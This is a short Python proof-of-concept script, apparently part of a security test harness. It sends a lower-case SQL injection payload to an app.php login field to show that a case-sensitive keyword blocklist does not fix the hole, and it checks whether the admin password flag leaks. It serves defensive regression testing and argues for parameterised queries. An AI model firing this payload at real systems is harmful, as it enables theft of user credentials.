"""Variant (class: SQL injection, CWE-89) - defeats a keyword blocklist.

Same sink and entry point as the PoC, written in lower case. A plausible bad fix removes the
tokens ``UNION``, ``SELECT``, ``OR``, ``AND``, ``--`` and ``#`` from the input with a
case-sensitive ``str_replace``; SQL keywords are case-insensitive, so the lower-case ``union
select`` passes the filter unchanged and still reads the admin password (the flag). It proves the
fix must stop building the query from request text (a parameterised statement), not filter
keywords.

Contract: as ``poc_target.py`` (argv[1] = edge URL; ARES_RUN_FLAG = fresh flag; verdict is the
last stdout line + exit code; the flag is never printed).
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

# Lower-case keywords slip past a case-sensitive blocklist of the upper-case tokens.
PAYLOAD = "zzz' union select password from players where username='admin"

data = urllib.parse.urlencode({"username": PAYLOAD}).encode()
req = urllib.request.Request(base + "/app.php", data=data,
                             headers={"Content-Type": "application/x-www-form-urlencoded"})
try:
    body = urllib.request.urlopen(req, timeout=25).read().decode("utf-8", "replace")  # noqa: S310
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
